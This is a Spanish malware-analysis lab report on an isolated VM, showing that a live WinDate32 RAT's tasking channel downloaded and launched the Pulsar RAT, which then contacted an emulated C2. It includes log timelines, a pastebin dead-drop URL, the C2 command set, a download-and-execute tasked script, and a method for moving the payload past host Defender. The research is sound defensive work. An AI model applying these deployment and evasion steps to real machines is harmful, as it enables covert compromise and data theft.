# Capstone: despliegue de Pulsar via tasking WinDate32 (2026-12-21)

**Ciclo:** continuacion de F28 sobre savestate (VM `gminst4ll-analysis`, RAT WinDate32 vivo pid 1960)
**Resultado: EXITO COMPLETO** — la cadena tasking → descarga → ejecucion → connect-back Pulsar → comandos C2 se cerro end-to-end dentro del laboratorio aislado (VM sin NICs: `nic1..8="none"`).

## 1. Linea temporal verificada (hora guest, UTC)

| Hora | Evento | Fuente |
|---|---|---|
| 21:46:5x | Entrega de archivos al guest via guestcontrol (`tasking.ps1`, `pulsar_appy_labcert.aes`, `pulsar_labc2.crt/.key`, `gminst-infra-server.exe` rebuild) | Sysmon EID11 (VBoxService.exe) |
| 21:47:08.5 | Infra rebuild arranca: DNS/udp53, HTTP/80, HTTPS/443, C2-TLS/4444 | `infra_hits.log` |
| 21:47:08.728 | RAT GET `https://127.0.0.1/api/client/<uuid-b64>` → respuesta tasking de **1699 bytes** (`scripts[]` con el deploy en base64) | `infra_hits.log` |
| 21:47:08.796 | **63 ms despues**: el script tasked ejecuta `GET http://127.0.0.1/appy.exe` → 200, **1.950.208 bytes**, label `pulsar-appy` | `infra_hits.log` |
| 21:47:08.779 | Sysmon EID11: `powershell.exe` (pid 1960, el RAT) crea `C:\ProgramData\WinDate32\pulsar_appy.exe` | Sysmon |
| 21:47:09.144 | `tasking-deploy.log`: `downloaded=... sha256=554b23b2…` — **hash identico al binario parcheado** | log guest |
| 21:47:09.451 | Sysmon EID1: `pulsar_appy.exe` pid 2972, padre `powershell.exe` pid 1960 (`-File C:\ProgramData\WinDate32\script.ps1`) | Sysmon |
| 21:47:12.43 | Pulsar resuelve su dead-drop: `GET https://pastebin.com/raw/H2JvSRJP` → 200, 14 bytes = `127.0.0.1:4444` | `infra_hits.log` |
| 21:47:13.127 | **C2-CONNECT** a 127.0.0.1:4444 → handshake **TLSv1.2 `ECDHE-RSA-AES256-GCM-SHA384`** — el certificado de laboratorio parcheado fue aceptado | `infra_hits.log` |
| 21:47:15.02 | Frame **subtype 36 ClientIdentification** (714 B): version `1.6.6`, `Windows 10 Pro 64 Bit`, user `analyst`, host `ANALYSIS-VM`, hwid `3074EB62…`, master key `73DFD4EE…` presente | frame 9 |
| 21:47:15.02 | Emulador TX: `ClientIdentificationResult` + `GetSystemInfo`(96) + `GetKeyloggerLogsDirectory`(54) + `GetProcesses`(94) + `GetDrives`(123) | `infra_hits.log` |
| 21:47:15.2-16.0 | Pulsar responde: subtype 20 (37 B), **11** system info (CPU i7-10700F, 8191 MB, GPU VirtualBox), **14** keylog dir `C:\Users\analyst\AppData\Roaming\Logs`, **95** lista de procesos (2411 B), **124** drives (A:/C:/D:/E:/F:) | frames 10-14 |
| 21:47:21+ | Polling WinDate32 continua; respuestas ahora **102 bytes** (`new_run:false, scripts:[]`) — el flag `tasking_done.flag` freno el re-despliegue | `infra_hits.log` |

## 2. Causalidad demostrada

La cadena causal queda cerrada con precision de milisegundos:

```
tasking 1699B (t=08.728) → descarga appy.exe (t=08.796, Δ=68ms)
→ EID11 write por pid 1960 (t=08.779) → EID1 spawn pid 2972 (t=09.451)
→ Pulsar dead-drop (t=12.43) → C2 connect (t=13.13) → identificacion (t=15.02)
```

El padre del proceso Pulsar es **el propio RAT WinDate32** (pid 1960): la ejecucion
fue causada por el canal de tasking, no por un lanzamiento manual — este es el
hallazgo que el capstone debia demostrar.

## 3. Comparacion con la ejecucion directa del 2026-12-15

| Aspecto | Directa (15-dic, `pulsar-c2-run/`) | Via tasking (21-dic) |
|---|---|---|
| Lanzador | manual en guest | `powershell.exe` RAT pid 1960 via `Invoke-Expression` tasked |
| Resolucion C2 | dead-drop paste `H2JvSRJP` → 127.0.0.1:4444 | identico |
| TLS | lab cert aceptado | identico (`ECDHE-RSA-AES256-GCM-SHA384`) |
| ClientIdentification | subtype 36 | identico (714 B) |
| Comandos respondidos | system info / keylog dir / processes / drives | identico (subtypes 11, 14, 95, 124) |
| Errores geo | — | subtype 13: `ipwho.is`, `api.ipify.org` no resuelven (DNS fake no los cubre → degradacion elegante, igual que `ip-api.com` en WinDate32) |

El comportamiento del payload es indistinguible del run directo: el canal de
tasking es un vector de despliegue funcional para la etapa final.

## 4. Cambios de infra (commiteados)

1. `scripts/dynamic/gminst_infra_server.py` — el handler `/api/client/` ahora sirve
   tasking **desde archivo**: `C:\infra\data\tasking.ps1` hasta que exista
   `tasking_done.flag`; despues responde `new_run:false`. Permite cambiar el
   tasking sin rebuild PyInstaller (el punto debil del plan original).
2. `scripts/dynamic/tasking_pulsar_deploy.ps1` — script tasked: lock atomico
   `CreateNew` sobre el flag, `WebClient.DownloadFile` de `http://127.0.0.1/appy.exe`,
   log con sha256 y `Start-Process`. Si falla, borra el flag para reintentar.
3. `scripts/dynamic/patch_pulsar_labcert.py` — refactor: `build_patched_pulsar(src: bytes)`
   separa el parcheo (en memoria) de la escritura a disco, permitiendo parchear
   bytes extraidos por pipe sin materializar el PE en el host.

## 5. Nota operativa nueva: transporte del PE sin tocar Defender del host

El PE de Pulsar nunca existio descomprimido en el host: `UnRAR p -idq` →
`build_patched_pulsar` en memoria → cifrado AES-CBC a
`capstone-20261221/pulsar_appy_labcert.aes` → copyto → descifrado in-guest por
`decrypt_pulsar_payload.ps1` con verificacion sha256. Esto elimina la carrera
contra la purga de Defender documentada en PULSAR-ORIGINAL-RECOVERY §4.

## 6. Evidencia en disco (host)

`derived/lab/dyn/capstone-20261221/`:
- `evidence/infra_hits.log` — log completo de infra (tasking, descarga, C2)
- `evidence/tasking-deploy.log` — hash del drop verificado por el script tasked
- `evidence/c2_frames/` — 14 frames crudos del handshake+comandos
- `evidence/posts/` — PCINFOs del check-in WinDate32
- `evidence/capstone-sysmon.csv` — export Sysmon EID 1/3/11/22 de la ventana
- `payload-manifest.json`, `decrypt_pulsar_payload.ps1`, `pulsar_appy_labcert.aes`

Hashes clave: original `5b20cb36…`, parcheado `554b23b2e33ea094e26d4e821c51a78c03964f6914f30bab8ac0dd3b80c90400` (1.950.208 B), cert `9b20ace1…`.

## 7. Limitaciones

- Pulsar sigue vivo (pid 2972) al momento del savestate; no instalo persistencia
  propia (HKCU Run limpio — la instalacion es un comando C2, no automatica).
- Los servicios de geolocalizacion (`ipwho.is`, `api.ipify.org`) no estan cubiertos
  por el DNS fake; Pulsar reporta el error y continua — no bloquea el endgame.
- El subtype 20 quedo identificado tras consultar PULSAR-PROTOBUF-MATRIX: es
  `SetUserActiveWindowStatus` (cliente→servidor, telemetria del titulo de ventana activa).
  El contenido observado — la ruta de `gminst-infra-server.exe` — era el titulo de la ventana
  consola de la propia infra de laboratorio en primer plano en el guest. Comportamiento correcto
  y esperado del RAT; la matriz queda validada por un 12º subtype observado en dinamica.
